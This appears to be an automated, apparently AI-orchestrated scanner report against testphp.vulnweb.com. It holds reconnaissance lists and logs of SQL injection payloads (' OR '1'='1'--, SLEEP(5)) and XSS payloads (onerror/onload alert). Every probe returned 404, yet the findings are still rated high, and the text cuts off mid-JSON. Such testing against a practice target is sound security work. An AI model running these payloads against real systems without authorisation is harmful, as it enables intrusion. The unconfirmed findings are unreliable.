# WebHunter Report: TestPHP VulnWeb

## Executive Summary
- Findings: 6
- Assets discovered: 15
- Endpoints mapped: 4
- Attack surface score: 2.0

## Severity Breakdown
- critical: 0
- high: 4
- medium: 2
- low: 0
- info: 0

## Recon Intelligence
- Assets:
  - www.testphp.vulnweb.com
  - api.testphp.vulnweb.com
  - app.testphp.vulnweb.com
  - admin.testphp.vulnweb.com
  - staging.testphp.vulnweb.com
  - dev.testphp.vulnweb.com
  - cdn.testphp.vulnweb.com
  - status.testphp.vulnweb.com
  - mail.testphp.vulnweb.com
  - ns2.testphp.vulnweb.com
  - ns1.testphp.vulnweb.com
  - ftp.testphp.vulnweb.com
  - smtp.testphp.vulnweb.com
  - webmail.testphp.vulnweb.com
  - autodiscover.testphp.vulnweb.com
- Services/queries:
  - hostname:"testphp.vulnweb.com"
  - ssl.cert.subject.cn:"testphp.vulnweb.com"
  - hostname:"testphp.vulnweb.com" port:9200
  - hostname:"testphp.vulnweb.com" port:27017
  - hostname:"testphp.vulnweb.com" port:6379
  - hostname:"testphp.vulnweb.com" port:5432
  - hostname:"testphp.vulnweb.com" port:11211
  - hostname:"testphp.vulnweb.com" port:15672
  - hostname:"testphp.vulnweb.com" port:8080
  - hostname:"testphp.vulnweb.com" port:9090
  - hostname:"testphp.vulnweb.com" port:3000

## Coordination
- Phase: initial-planning
  - Solver order: google_dork, github, shodan, subdomain, js_analysis, idor, sqli, xss, ssrf
- Phase: post-recon-planning
  - Solver order: idor, sqli, xss, ssrf

## Findings
### Potential IDOR candidate
- Type: idor
- Severity: high
- Endpoint: `/api/users/{id}`

Evidence:
- Endpoint appears to expose object references

Reproduction:
- Replay victim object request using attacker session
- Compare content-level equivalence, not only status code
- Try advanced object-reference mutations: Swap victim object ID into attacker request, Move object ID between path, query, and body, Wrap scalar IDs in arrays or duplicate parameters

### Potential SQL injection surface
- Type: sqli
- Severity: high
- Endpoint: `/api/users/{id}`

Evidence:
- Query-like parameters likely influence backend SQL

Reproduction:
- Probe /api/users/{id} with seed payloads from available wordlists: ', ' OR '1'='1'--, 1 AND 1=1
- If the response shifts, use ORDER BY / UNION / blind follow-ups tuned to the endpoint and prior errors: 1 AND SLEEP(5)
- Measure response diff across query, JSON-body, and header injection points

Tool Results:
```json
{
  "native": [],
  "mcp": []
}
```
Active Probe:
- Target: id via query
- Baseline: status 404, json=False, stacktrace=False
- Capture: session sqli:/api/users/{id} with 4 requests
- Attempts:
  - wordlist payload `'` -> 404
  - wordlist payload `' OR '1'='1'--` -> 404
  - crafted payload `1 AND SLEEP(5)` -> 404
```json
{
  "active": true,
  "parameter": "id",
  "location": "query",
  "capture": {
    "session": "sqli:/api/users/{id}",
    "count": 4,
    "status_codes": [
      404,
      404,
      404,
      404
    ],
    "labels": [
      "GET http://testphp.vulnweb.com/api/users/{id}?id=wh-sqli-baseline",
      "GET http://testphp.vulnweb.com/api/users/{id}?id=%27",
      "GET http://testphp.vulnweb.com/api/users/{id}?id=%27+OR+%271%27%3D%271%27--",
      "GET http://testphp.vulnweb.com/api/users/{id}?id=1+AND+SLEEP%285%29"
    ]
  },
  "proxy": {
    "enabled": false
  },
  "baseline": {
    "status_code": 404,
    "likely_json": false,
    "has_stacktrace": false
  },
  "attempts": [
    {
      "payload": "'",
      "source": "wordlist",
      "rationale": "baseline probe from curated payload list",
      "status_code": 404,
      "diff_notes": [
        "Headers changed: Date"
      ],
      "elapsed_ms_delta": 101,
      "new_reflections": [],
      "stacktrace": false,
      "likely_json": false,
      "evidence_path": "evidence/sqli-900e9169ef-1.diff"
    },
    {
      "payload": "' OR '1'='1'--",
      "source": "wordlist",
      "rationale": "baseline probe from curated payload list",
      "status_code": 404,
      "diff_notes": [
        "Headers changed: Date"
      ],
      "elapsed_ms_delta": 101,
      "new_reflections": [],
      "stacktrace": false,
      "likely_json": false,
      "evidence_path": "evidence/sqli-900e9169ef-2.diff"
    },
    {
      "payload": "1 AND SLEEP(5)",
      "source": "crafted",
      "rationale": "Fallback blind probe after baseline and error-based checks are exhausted",
      "status_code": 404,
      "diff_notes": [
        "Headers changed: Date"
      ],
      "elapsed_ms_delta": 101,
      "new_reflections": [],
      "stacktrace": false,
      "likely_json": false,
      "evidence_path": "evidence/sqli-900e9169ef-3.diff"
    }
  ],
  "stop_conditions": {
    "max_attempts": 4,
    "stop_on_reflection": false,
    "stop_on_error_status": false
  }
}
```
Prompt Context:
```json
{
  "system_prompt_loaded": true,
  "environment": {
    "cwd": "/home/kyyblin/fuzly",
    "project_root": "/home/kyyblin/fuzly/webhunter",
    "wordlist_root": "/usr/share/wordlists",
    "wordlists": {
      "common_paths": [
        "/home/kyyblin/fuzly/webhunter/knowledge/wordlists/common_paths.txt",
        "/usr/share/wordlists/common/common.txt",
        "/usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt"
      ],
      "api_endpoints": [
        "/home/kyyblin/fuzly/webhunter/knowledge/wordlists/api_endpoints.txt"
      ],
      "parameter_names": [
        "/home/kyyblin/fuzly/webhunter/knowledge/wordlists/parameter_names.txt"
      ],
      "xss": [
        "/usr/share/wordlists/SecLists/Fuzzing/XSS/robot-friendly/XSS-Cheat-Sheet-PortSwigger.txt",
        "/usr/share/wordlists/SecLists/Fuzzing/XSS/Polyglots/XSS-Polyglots.txt"
      ],
      "sqli": [
        "/usr/share/wordlists/SecLists/Fuzzing/Databases/SQLi/Generic-SQLi.txt",
        "/usr/share/wordlists/SecLists/Fuzzing/Databases/SQLi/SQLi-Polyglots.txt",
        "/usr/share/wordlists/SecLists/Fuzzing/Databases/SQLi/sqli.auth.bypass.txt"
      ],
      "path_traversal": [
        "/usr/share/wordlists/SecLists/Fuzzing/LFI/LFI-Jhaddix.txt",
        "/usr/share/wordlists/SecLists/Fuzzing/LFI/LFI-linux-and-windows_by-1N3@CrowdShield.txt"
      ]
    },
    "chromium_available": true,
    "active_http_probing": true,
    "browser_capture": false,
    "proxy_listener": false,
    "request_scheme": "http"
  },
  "orchestrator_context": {
    "coordinator_guidance": {},
    "target_domain": "testphp.vulnweb.com",
    "phase": "exploitation"
  },
  "native_tools": [
    {
      "name": "http_client",
      "description": "Raw HTTP requests with query/body/header control",
      "prefer_mcp_module": "http-request-mcp"
    },
    {
      "name": "request_workbench",
      "description": "Replay, diff, and repeater-style request queue",
      "prefer_mcp_module": "request-replay-mcp"
    },
    {
      "name": "traffic_capture",
      "description": "Session-based request/response capture",
      "prefer_mcp_module": "traffic-capture-mcp"
    },
    {
      "name": "local_proxy",
      "description": "Local HTTP proxy listener with CONNECT tunneling",
      "prefer_mcp_module": "local-proxy-mcp"
    },
    {
      "name": "browser_manager",
      "description": "Chromium headless DOM dump and screenshot capture",
      "prefer_mcp_module": "browser-manager-mcp"
    },
    {
      "name": "screenshot_manager",
      "description": "Screenshot path reservation and browser capture",
      "prefer_mcp_module": "screenshot-manager-mcp"
    },
    {
      "name": "vision_analyzer",
      "description": "Lightweight screenshot inspection and dimensions"
    },
    {
      "name": "wordlist_catalog",
      "description": "System and repo wordlist discovery",
      "prefer_mcp_module": "wordlist-catalog-mcp"
    },
    {
      "name": "evidence_collector",
      "description": "Persist request/response pairs and diffs",
      "prefer_mcp_module": "evidence-collector-mcp"
    }
  ],
  "mcp_modules": [
    {
      "name": "http-client-mcp",
      "description": "Expose raw HTTP client capabilities and proxy state.",
      "preferred_when": "The coordinator needs capability discovery without sending traffic."
    },
    {
      "name": "http-request-mcp",
      "description": "Send a concrete HTTP request through the MCP boundary and return request/response traces.",
      "preferred_when": "The coordinator wants isolated request execution or a server-mediated HTTP action."
    },
    {
      "name": "request-workbench-mcp",
      "description": "Expose replay, diff, and repeater-style request queue capabilities.",
      "preferred_when": "The coordinator needs replay/diff capabilities but not an immediate replay."
    },
    {
      "name": "request-replay-mcp",
      "description": "Replay a captured request with optional overrides and optional baseline diff.",
      "preferred_when": "A solver already has a request trace and wants MCP-mediated replay or diffing."
    },
    {
      "name": "traffic-capture-mcp",
      "description": "Inspect or initialize capture sessions for requests and responses.",
      "preferred_when": "The coordinator wants session-level traffic context from prior MCP actions."
    },
    {
      "name": "local-proxy-mcp",
      "description": "Expose local proxy listener capabilities and bind configuration.",
      "preferred_when": "A solver needs to know whether proxy mediation is available before probing."
    },
    {
      "name": "browser-manager-mcp",
      "description": "Report browser automation and screenshot capabilities.",
      "preferred_when": "The coordinator needs browser capability discovery before assigning visual checks."
    },
    {
      "name": "screenshot-manager-mcp",
      "description": "Reserve screenshot paths for browser capture.",
      "preferred_when": "The solver wants MCP-mediated artifact reservation before browser capture."
    },
    {
      "name": "wordlist-catalog-mcp",
      "description": "Inventory available system and repo wordlists.",
      "preferred_when": "The coordinator wants server-mediated wordlist discovery or payload inventory."
    },
    {
      "name": "evidence-collector-mcp",
      "description": "Expose evidence storage location for captured artifacts.",
      "preferred_when": "The coordinator wants to persist or reference output paths via MCP."
    }
  ],
  "configured_mcp_servers": [
    {
      "name": "fuzzforge",
      "command": [
        "python3",
        "-m",
        "webhunter.mcp.fuzzforge_server"
      ],
      "cwd": "."
    }
  ]
}
```

### Potential SQL injection surface
- Type: sqli
- Severity: high
- Endpoint: `/api/search`

Evidence:
- Query-like parameters likely influence backend SQL

Reproduction:
- Probe /api/search with seed payloads from available wordlists: ', ' OR '1'='1'--, 1 AND 1=1
- If the response shifts, use ORDER BY / UNION / blind follow-ups tuned to the endpoint and prior errors: 1 AND SLEEP(5)
- Measure response diff across query, JSON-body, and header injection points

Tool Results:
```json
{
  "native": [],
  "mcp": []
}
```
Active Probe:
- Target: q via query
- Baseline: status 404, json=False, stacktrace=False
- Capture: session sqli:/api/search with 4 requests
- Attempts:
  - wordlist payload `'` -> 404
  - wordlist payload `' OR '1'='1'--` -> 404
  - crafted payload `1 AND SLEEP(5)` -> 404
```json
{
  "active": true,
  "parameter": "q",
  "location": "query",
  "capture": {
    "session": "sqli:/api/search",
    "count": 4,
    "status_codes": [
      404,
      404,
      404,
      404
    ],
    "labels": [
      "GET http://testphp.vulnweb.com/api/search?q=wh-sqli-baseline",
      "GET http://testphp.vulnweb.com/api/search?q=%27",
      "GET http://testphp.vulnweb.com/api/search?q=%27+OR+%271%27%3D%271%27--",
      "GET http://testphp.vulnweb.com/api/search?q=1+AND+SLEEP%285%29"
    ]
  },
  "proxy": {
    "enabled": false
  },
  "baseline": {
    "status_code": 404,
    "likely_json": false,
    "has_stacktrace": false
  },
  "attempts": [
    {
      "payload": "'",
      "source": "wordlist",
      "rationale": "baseline probe from curated payload list",
      "status_code": 404,
      "diff_notes": [],
      "elapsed_ms_delta": 102,
      "new_reflections": [],
      "stacktrace": false,
      "likely_json": false,
      "evidence_path": "evidence/sqli-d03e024058-1.diff"
    },
    {
      "payload": "' OR '1'='1'--",
      "source": "wordlist",
      "rationale": "baseline probe from curated payload list",
      "status_code": 404,
      "diff_notes": [
        "Headers changed: Date"
      ],
      "elapsed_ms_delta": 206,
      "new_reflections": [],
      "stacktrace": false,
      "likely_json": false,
      "evidence_path": "evidence/sqli-d03e024058-2.diff"
    },
    {
      "payload": "1 AND SLEEP(5)",
      "source": "crafted",
      "rationale": "Fallback blind probe after baseline and error-based checks are exhausted",
      "status_code": 404,
      "diff_notes": [
        "Headers changed: Date"
      ],
      "elapsed_ms_delta": 203,
      "new_reflections": [],
      "stacktrace": false,
      "likely_json": false,
      "evidence_path": "evidence/sqli-d03e024058-3.diff"
    }
  ],
  "stop_conditions": {
    "max_attempts": 4,
    "stop_on_reflection": false,
    "stop_on_error_status": false
  }
}
```
Prompt Context:
```json
{
  "system_prompt_loaded": true,
  "environment": {
    "cwd": "/home/kyyblin/fuzly",
    "project_root": "/home/kyyblin/fuzly/webhunter",
    "wordlist_root": "/usr/share/wordlists",
    "wordlists": {
      "common_paths": [
        "/home/kyyblin/fuzly/webhunter/knowledge/wordlists/common_paths.txt",
        "/usr/share/wordlists/common/common.txt",
        "/usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt"
      ],
      "api_endpoints": [
        "/home/kyyblin/fuzly/webhunter/knowledge/wordlists/api_endpoints.txt"
      ],
      "parameter_names": [
        "/home/kyyblin/fuzly/webhunter/knowledge/wordlists/parameter_names.txt"
      ],
      "xss": [
        "/usr/share/wordlists/SecLists/Fuzzing/XSS/robot-friendly/XSS-Cheat-Sheet-PortSwigger.txt",
        "/usr/share/wordlists/SecLists/Fuzzing/XSS/Polyglots/XSS-Polyglots.txt"
      ],
      "sqli": [
        "/usr/share/wordlists/SecLists/Fuzzing/Databases/SQLi/Generic-SQLi.txt",
        "/usr/share/wordlists/SecLists/Fuzzing/Databases/SQLi/SQLi-Polyglots.txt",
        "/usr/share/wordlists/SecLists/Fuzzing/Databases/SQLi/sqli.auth.bypass.txt"
      ],
      "path_traversal": [
        "/usr/share/wordlists/SecLists/Fuzzing/LFI/LFI-Jhaddix.txt",
        "/usr/share/wordlists/SecLists/Fuzzing/LFI/LFI-linux-and-windows_by-1N3@CrowdShield.txt"
      ]
    },
    "chromium_available": true,
    "active_http_probing": true,
    "browser_capture": false,
    "proxy_listener": false,
    "request_scheme": "http"
  },
  "orchestrator_context": {
    "coordinator_guidance": {},
    "target_domain": "testphp.vulnweb.com",
    "phase": "exploitation"
  },
  "native_tools": [
    {
      "name": "http_client",
      "description": "Raw HTTP requests with query/body/header control",
      "prefer_mcp_module": "http-request-mcp"
    },
    {
      "name": "request_workbench",
      "description": "Replay, diff, and repeater-style request queue",
      "prefer_mcp_module": "request-replay-mcp"
    },
    {
      "name": "traffic_capture",
      "description": "Session-based request/response capture",
      "prefer_mcp_module": "traffic-capture-mcp"
    },
    {
      "name": "local_proxy",
      "description": "Local HTTP proxy listener with CONNECT tunneling",
      "prefer_mcp_module": "local-proxy-mcp"
    },
    {
      "name": "browser_manager",
      "description": "Chromium headless DOM dump and screenshot capture",
      "prefer_mcp_module": "browser-manager-mcp"
    },
    {
      "name": "screenshot_manager",
      "description": "Screenshot path reservation and browser capture",
      "prefer_mcp_module": "screenshot-manager-mcp"
    },
    {
      "name": "vision_analyzer",
      "description": "Lightweight screenshot inspection and dimensions"
    },
    {
      "name": "wordlist_catalog",
      "description": "System and repo wordlist discovery",
      "prefer_mcp_module": "wordlist-catalog-mcp"
    },
    {
      "name": "evidence_collector",
      "description": "Persist request/response pairs and diffs",
      "prefer_mcp_module": "evidence-collector-mcp"
    }
  ],
  "mcp_modules": [
    {
      "name": "http-client-mcp",
      "description": "Expose raw HTTP client capabilities and proxy state.",
      "preferred_when": "The coordinator needs capability discovery without sending traffic."
    },
    {
      "name": "http-request-mcp",
      "description": "Send a concrete HTTP request through the MCP boundary and return request/response traces.",
      "preferred_when": "The coordinator wants isolated request execution or a server-mediated HTTP action."
    },
    {
      "name": "request-workbench-mcp",
      "description": "Expose replay, diff, and repeater-style request queue capabilities.",
      "preferred_when": "The coordinator needs replay/diff capabilities but not an immediate replay."
    },
    {
      "name": "request-replay-mcp",
      "description": "Replay a captured request with optional overrides and optional baseline diff.",
      "preferred_when": "A solver already has a request trace and wants MCP-mediated replay or diffing."
    },
    {
      "name": "traffic-capture-mcp",
      "description": "Inspect or initialize capture sessions for requests and responses.",
      "preferred_when": "The coordinator wants session-level traffic context from prior MCP actions."
    },
    {
      "name": "local-proxy-mcp",
      "description": "Expose local proxy listener capabilities and bind configuration.",
      "preferred_when": "A solver needs to know whether proxy mediation is available before probing."
    },
    {
      "name": "browser-manager-mcp",
      "description": "Report browser automation and screenshot capabilities.",
      "preferred_when": "The coordinator needs browser capability discovery before assigning visual checks."
    },
    {
      "name": "screenshot-manager-mcp",
      "description": "Reserve screenshot paths for browser capture.",
      "preferred_when": "The solver wants MCP-mediated artifact reservation before browser capture."
    },
    {
      "name": "wordlist-catalog-mcp",
      "description": "Inventory available system and repo wordlists.",
      "preferred_when": "The coordinator wants server-mediated wordlist discovery or payload inventory."
    },
    {
      "name": "evidence-collector-mcp",
      "description": "Expose evidence storage location for captured artifacts.",
      "preferred_when": "The coordinator wants to persist or reference output paths via MCP."
    }
  ],
  "configured_mcp_servers": [
    {
      "name": "fuzzforge",
      "command": [
        "python3",
        "-m",
        "webhunter.mcp.fuzzforge_server"
      ],
      "cwd": "."
    }
  ]
}
```

### Potential XSS injection point
- Type: xss
- Severity: medium
- Endpoint: `/api/search`

Evidence:
- Parameter names suggest reflected input context

Reproduction:
- Inject a unique canary into candidate params on /api/search and identify the exact reflection context
- Start with minimal context-fit payloads from available wordlists: <img src=x onerror=alert(1)>, <svg onload=alert(1)>, <details open ontoggle=alert(1)>
- If seeds fail, craft context-specific follow-ups: <details open ontoggle=alert(1)>
- Confirm reflection context and sink with browser/CDP

Tool Results:
```json
{
  "native": [],
  "mcp": []
}
```
Active Probe:
- Target: q via query
- Baseline: status 404, json=False, stacktrace=False
- Capture: session xss:/api/search with 4 requests
- Attempts:
  - wordlist payload `<img src=x onerror=alert(1)>` -> 404
  - wordlist payload `<svg onload=alert(1)>` -> 404
  - crafted payload `<details open ontoggle=alert(1)>` -> 404
```json
{
  "active": true,
  "parameter": "q",
  "location": "query",
  "capture": {
    "session": "xss:/api/search",
    "count": 4,
    "status_codes": [
      404,
      404,
      404,
      404
    ],
    "labels": [
      "GET http://testphp.vulnweb.com/api/search?q=wh-xss-baseline",
      "GET http://testphp.vulnweb.com/api/search?q=%3Cimg+src%3Dx+onerror%3Dalert%281%29%3E",
      "GET http://testphp.vulnweb.com/api/search?q=%3Csvg+onload%3Dalert%281%29%3E",
      "GET http://testphp.vulnweb.com/api/search?q=%3Cdetails+open+ontoggle%3Dalert%281%29%3E"
    ]
  },
  "proxy": {
    "enabled": false
  },
  "baseline": {
    "status_code": 404,
    "likely_json": false,
    "has_stacktrace": false
  },
  "attempts": [
    {
      "payload": "<img src=x onerror=alert(1)>",
      "source": "wordlist",
      "rationale": "baseline probe from curated payload list",
      "status_code": 404,
      "diff_notes": [],
      "elapsed_ms_delta": -235,
      "new_reflections": [],
      "stacktrace": false,
      "likely_json": false,
      "evidence_path": "evidence/xss-ee27ed0b6a-1.diff"
    },
    {
      "payload": "<svg onload=alert(1)>",
      "source": "wordlist",
      "rationale": "baseline probe from curated payload list",
      "status_code": 404,
      "diff_notes": [
        "Headers changed: Date"
      ],
      "elapsed_ms_delta": -64,
      "new_reflections": [],
      "stacktrace": false,
      "likely_json": false,
      "evidence_path": "evidence/xss-ee27ed0b6a-2.diff"
    },
    {
      "payload": "<details open ontoggle=alert(1)>",
      "source": "crafted",
      "rationale": "Minimal event-driven HTML payload after baseline reflection mapping",
      "status_code": 404,
      "diff_notes": [
        "Headers changed: Date"
      ],
      "elapsed_ms_delta": -47,
      "new_reflections": [],
      "stacktrace": false,
      "likely_json": false,
      "evidence_path": "evidence/xss-ee27ed0b6a-3.diff"
    }
  ],
  "stop_conditions": {
    "max_attempts": 4,
    "stop_on_reflection": false,
    "stop_on_error_status": false
  }
}
```
Prompt Context:
```json
{
  "system_prompt_loaded": true,
  "environment": {
    "cwd": "/home/kyyblin/fuzly",
    "project_root": "/home/kyyblin/fuzly/webhunter",
    "wordlist_root": "/usr/share/wordlists",
    "wordlists": {
      "common_paths": [
        "/home/kyyblin/fuzly/webhunter/knowledge/wordlists/common_paths.txt",
        "/usr/share/wordlists/common/common.txt",
        "/usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt"
      ],
      "api_endpoints": [
        "/home/kyyblin/fuzly/webhunter/knowledge/wordlists/api_endpoints.txt"
      ],
      "parameter_names": [
        "/home/kyyblin/fuzly/webhunter/knowledge/wordlists/parameter_names.txt"
      ],
      "xss": [
        "/usr/share/wordlists/SecLists/Fuzzing/XSS/robot-friendly/XSS-Cheat-Sheet-PortSwigger.txt",
        "/usr/share/wordlists/SecLists/Fuzzing/XSS/Polyglots/XSS-Polyglots.txt"
      ],
      "sqli": [
        "/usr/share/wordlists/SecLists/Fuzzing/Databases/SQLi/Generic-SQLi.txt",
        "/usr/share/wordlists/SecLists/Fuzzing/Databases/SQLi/SQLi-Polyglots.txt",
        "/usr/share/wordlists/SecLists/Fuzzing/Databases/SQLi/sqli.auth.bypass.txt"
      ],
      "path_traversal": [
        "/usr/share/wordlists/SecLists/Fuzzing/LFI/LFI-Jhaddix.txt",
        "/usr/share/wordlists/SecLists/Fuzzing/LFI/LFI-linux-and-windows_by-1N3@CrowdShield.txt"
      ]
    },
    "chromium_available": true,
    "active_http_probing": true,
    "browser_capture": false,
    "proxy_listener": false,
    "request_scheme": "http"
  },
  "orchestrator_context": {
    "coordinator_guidance": {},
    "target_domain": "testphp.vulnweb.com",
    "phase": "exploitation"
  },
  "native_tools": [
    {
      "name": "http_client",
      "description": "Raw HTTP requests with query/body/header control",
      "prefer_mcp_module": "http-request-mcp"
    },
    {
      "name": "request_workbench",
      "description": "Replay, diff, and repeater-style request queue",
      "prefer_mcp_module": "request-replay-mcp"
    },
    {
      "name": "traffic_capture",
      "description": "Session-based request/response capture",
      "prefer_mcp_module": "traffic-capture-mcp"
    },
    {
      "name": "local_proxy",
      "description": "Local HTTP proxy listener with CONNECT tunneling",
      "prefer_mcp_module": "local-proxy-mcp"
    },
    {
      "name": "browser_manager",
      "description": "Chromium headless DOM dump and screenshot capture",
      "prefer_mcp_module": "browser-manager-mcp"
    },
    {
      "name": "screenshot_manager",
      "description": "Screenshot path reservation and browser capture",
      "prefer_mcp_module": "screenshot-manager-mcp"
    },
    {
      "name": "vision_analyzer",
      "description": "Lightweight screenshot inspection and dimensions"
    },
    {
      "name": "wordlist_catalog",
      "description": "System and repo wordlist discovery",
      "prefer_mcp_module": "wordlist-catalog-mcp"
    },
    {
      "name": "evidence_collector",
      "description": "Persist request/response pairs and diffs",
      "prefer_mcp_module": "evidence-collector-mcp"
    }
  ],
  "mcp_modules": [
    {
      "name": "http-client-mcp",
      "description": "Expose raw HTTP client capabilities and proxy state.",
      "preferred_when": "The coordinator needs capability discovery without sending traffic."
    },
    {
      "name": "http-request-mcp",
      "description": "Send a concrete HTTP request through the MCP boundary and return request/response traces.",
      "preferred_when": "The coordinator wants isolated request execution or a server-mediated HTTP action."
    },
    {
      "name": "request-workbench-mcp",
      "description": "Expose replay, diff, and repeater-style request queue capabilities.",
      "preferred_when": "The coordinator needs replay/diff capabilities but not an immediate replay."
    },
    {
      "name": "request-replay-mcp",
      "description": "Replay a captured request with optional overrides and optional baseline diff.",
      "preferred_when": "A solver already has a request trace and wants MCP-mediated replay or diffing."
    },
    {
      "name": "traffic-capture-mcp",
      "description": "Inspect or initialize capture sessions for requests and responses.",
      "preferred_when": "The coordinator wants session-level traffic context from prior MCP actions."
    },
    {
      "name": "local-proxy-mcp",
      "description": "Expose local proxy listener capabilities and bind configuration.",
      "preferred_when": "A solver needs to know whether proxy mediation is available before probing."
    },
    {
      "name": "browser-manager-mcp",
      "description": "Report browser automation and screenshot capabilities.",
      "preferred_when": "The coordinator needs browser capability discovery before assigning visual checks."
    },
    {
      "name": "screenshot-manager-mcp",
      "description": "Reserve screenshot paths for browser capture.",
      "preferred_when": "The solver wants MCP-mediated artifact reservation before browser capture."
    },
    {
      "name": "wordlist-catalog-mcp",
      "description": "Inventory available system and repo wordlists.",
      "preferred_when": "The coordinator wants server-mediated wordlist discovery or payload inventory."
    },
    {
      "name": "evidence-collector-mcp",
      "description": "Expose evidence storage location for captured artifacts.",
      "preferred_when": "The coordinator wants to persist or reference output paths via MCP."
    }
  ],
  "configured_mcp_servers": [
    {
      "name": "fuzzforge",
      "command": [
        "python3",
        "-m",
        "webhunter.mcp.fuzzforge_server"
      ],
      "cwd": "."
    }
  ]
}
```

### Potential XSS injection point
- Type: xss
- Severity: medium
- Endpoint: `/api/profile/update`

Evidence:
- Parameter names suggest reflected input context

Reproduction:
- Inject a unique canary into candidate params on /api/profile/update and identify the exact reflection context
- Start with minimal context-fit payloads from available wordlists: <img src=x onerror=alert(1)>, <svg onload=alert(1)>, <details open ontoggle=alert(1)>
- If seeds fail, craft context-specific follow-ups: <details open ontoggle=alert(1)>
- Confirm reflection context and sink with browser/CDP

Tool Results:
```json
{
  "native": [],
  "mcp": []
}
```
Active Probe:
- Target: name via json
- Baseline: status 404, json=False, stacktrace=False
- Capture: session xss:/api/profile/update with 4 requests
- Attempts:
  - wordlist payload `<img src=x onerror=alert(1)>` -> 404
  - wordlist payload `<svg onload=alert(1)>` -> 404
  - crafted payload `<details open ontoggle=alert(1)>` -> 404
```json
{
  "active": true,
  "parameter": "name",
  "location": "json",
  "capture": {
    "session": "xss:/api/profile/update",
    "count": 4,
    "status_codes": [
      404,
      404,
      404,
      404
    ],
    "labels": [
      "POST http://testphp.vulnweb.com/api/profile/update",
      "POST http://testphp.vulnweb.com/api/profile/update",
      "POST http://testphp.vulnweb.com/api/profile/update",
      "POST http://testphp.vulnweb.com/api/profile/update"
    ]
  },
  "proxy": {
    "enabled": false
  },
  "baseline": {
    "status_code": 404,
    "likely_json": false,
    "has_stacktrace": false
  },
  "attempts": [
    {
      "payload": "<img src=x onerror=alert(1)>",
      "source": "wordlist",
      "rationale": "baseline probe from curated payload list",
      "status_code": 404,
      "diff_notes": [
        "Headers changed: Date"
      ],
      "elapsed_ms_delta": -61,
      "new_reflections": [],
      "stacktrace": false,
      "likely_json": false,
      "evidence_path": "evidence/xss-1ab015dd0f-1.diff"
    },
    {
      "payload": "<svg onload=alert(1)>",
      "source": "wordlist",
      "rationale": "baseline probe from curated payload list",
      "status_code": 404,
      "diff_notes": [
        "Headers changed: Date"
      ],
      "elapsed_ms_delta": 20,
      "new_reflections": [],
      "stacktrace": false,
      "likely_json": false,
      "evidence_path": "evidence/xss-1ab015dd0f-2.diff"
    },
    {
      "payload": "<details open ontoggle=alert(1)>",
      "source": "crafted",
      "rationale": "Minimal event-driven HTML payload after baseline reflection mapping",
      "status_code": 404,
      "diff_notes": [
        "Headers changed: Date"
      ],
      "elapsed_ms_delta": 20,
      "new_reflections": [],
      "stacktrace": false,
      "likely_json": false,
      "evidence_path": "evidence/xss-1ab015dd0f-3.diff"
    }
  ],
  "stop_conditions": {
    "max_attempts": 4,
    "stop_on_reflection": false,
    "stop_on_error_status": false
  }
}
```
Prompt Context:
```json
{
  "system_prompt_loaded": true,
  "environment": {
    "cwd": "/home/kyyblin/fuzly",
    "project_root": "/home/kyyblin/fuzly/webhunter",
    "wordlist_root": "/usr/share/wordlists",
    "wordlists": {
      "common_paths": [
        "/home/kyyblin/fuzly/webhunter/knowledge/wordlists/common_paths.txt",
        "/usr/share/wordlists/common/common.txt",
        "/usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt"
      ],
      "api_endpoints": [
        "/home/kyyblin/fuzly/webhunter/knowledge/wordlists/api_endpoints.txt"
      ],
      "parameter_names": [
        "/home/kyyblin/fuzly/webhunter/knowledge/wordlists/parameter_names.txt"
      ],
      "xss": [
        "/usr/share/wordlists/SecLists/Fuzzing/XSS/robot-friendly/XSS-Cheat-Sheet-PortSwigger.txt",
        "/usr/share/wordlists/SecLists/Fuzzing/XSS/Polyglots/XSS-Polyglots.txt"
      ],
      "sqli": [
        "/usr/share/wordlists/SecLists/Fuzzing/Databases/SQLi/Generic-SQLi.txt",
        "/usr/share/wordlists/SecLists/Fuzzing/Databases/SQLi/SQLi-Polyglots.txt",
        "/usr/share/wordlists/SecLists/Fuzzing/Databases/SQLi/sqli.auth.bypass.txt"
      ],
      "path_traversal": [
        "/usr/share/wordlists/SecLists/Fuzzing/LFI/LFI-Jhaddix.txt",
        "/usr/share/wordlists/SecLists/Fuzzing/LFI/LFI-linux-and-windows_by-1N3@CrowdShield.txt"
      ]
    },
    "chromium_available": true,
    "active_http_probing": true,
    "browser_capture": false,
    "proxy_listener": false,
    "request_scheme": "http"
  },
  "orchestrator_context": {
    "coordinator_guidance": {},
    "target_domain": "testphp.vulnweb.com",
    "phase": "exploitation"
  },
  "native_tools": [
    {
      "name": "http_client",
      "description": "Raw HTTP requests with query/body/header control",
      "prefer_mcp_module": "http-request-mcp"
    },
    {
      "name": "request_workbench",
      "description": "Replay, diff, and repeater-style request queue",
      "prefer_mcp_module": "request-replay-mcp"
    },
    {
      "name": "traffic_capture",
      "description": "Session-based request/response capture",
      "prefer_mcp_module": "traffic-capture-mcp"
    },
    {
      "name": "local_proxy",
      "description": "Local HTTP proxy listener with CONNECT tunneling",
      "prefer_mcp_module": "local-proxy-mcp"
    },
    {
      "name": "browser_manager",
      "description": "Chromium headless DOM dump and screenshot capture",
      "prefer_mcp_module": "browser-manager-mcp"
    },
    {
      "name": "screenshot_manager",
      "description": "Screenshot path reservation and browser capture",
      "prefer_mcp_module": "screenshot-manager-mcp"
    },
    {
      "name": "vision_analyzer",
      "description": "Lightweight screenshot inspection and dimensions"
    },
    {
      "name": "wordlist_catalog",
      "description": "System and repo wordlist discovery",
      "prefer_mcp_module": "wordlist-catalog-mcp"
    },
    {
      "name": "evidence_collector",
      "description": "Persist request/response pairs and diffs",
      "prefer_mcp_module": "evidence-collector-mcp"
    }
  ],
  "mcp_modules": [
    {
      "name": "http-client-mcp",
      "description": "Expose raw HTTP client capabilities and proxy state.",
      "preferred_when": "The coordinator needs capability discovery without sending traffic."
    },
    {
      "name": "http-request-mcp",
      "description": "Send a concrete HTTP request through the MCP boundary and return request/response traces.",
      "preferred_when": "The coordinator wants isolated request execution or a server-mediated HTTP action."
    },
    {
      "name": "request-workbench-mcp",
      "description": "Expose replay, diff, and repeater-style request queue capabilities.",
      "preferred_when": "The coordinator needs replay/diff capabilities but not an immediate replay."
    },
    {
      "name": "request-replay-mcp",
      "description": "Replay a captured request with optional overrides and optional baseline diff.",
      "preferred_when": "A solver already has a request trace and wants MCP-mediated replay or diffing."
    },
    {
      "name": "traffic-capture-mcp",
      "description": "Inspect or initialize capture sessions for requests and responses.",
